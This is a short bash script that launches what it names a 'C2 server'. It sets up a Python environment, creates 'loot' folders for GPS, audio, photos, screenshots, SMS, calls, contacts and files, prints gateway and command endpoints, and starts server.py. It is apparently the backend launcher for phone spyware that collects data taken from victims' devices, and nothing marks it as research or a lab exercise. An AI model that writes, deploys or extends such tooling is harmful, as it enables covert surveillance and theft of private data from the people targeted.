#!/bin/bash

echo "========================================="
echo "  C2 Server Startup Script"
echo "========================================="
echo ""

# Check if Python 3 is installed
if ! command -v python3 &> /dev/null; then
    echo "❌ Python 3 is not installed!"
    echo "Please install Python 3.9 or later"
    exit 1
fi

echo "✓ Python 3 found: $(python3 --version)"
echo ""

# Check if virtual environment exists
if [ ! -d "venv" ]; then
    echo "Creating virtual environment..."
    python3 -m venv venv
    echo "✓ Virtual environment created"
fi

# Activate virtual environment
echo "Activating virtual environment..."
source venv/bin/activate

# Install dependencies
echo "Installing dependencies..."
pip install -q -r requirements.txt
echo "✓ Dependencies installed"
echo ""

# Create loot directories
echo "Creating loot directories..."
mkdir -p loot/{gps,audio,photos,screenshots,sms,calls,contacts,files,logs}
echo "✓ Loot directories created"
echo ""

# Display network information
echo "========================================="
echo "  Server Information"
echo "========================================="
echo "Local Access:    http://127.0.0.1:5051"
echo "Network Access:  http://$(ipconfig getifaddr en0 2>/dev/null || hostname -I | awk '{print $1}'):5051"
echo ""
echo "Gateway:         http://YOUR_IP:5051/gate"
echo "Commands:        http://YOUR_IP:5051/command"
echo "Health Check:    http://YOUR_IP:5051/health"
echo "========================================="
echo ""

# Start server
echo "Starting C2 server..."
echo "Press Ctrl+C to stop"
echo ""

python3 server.py
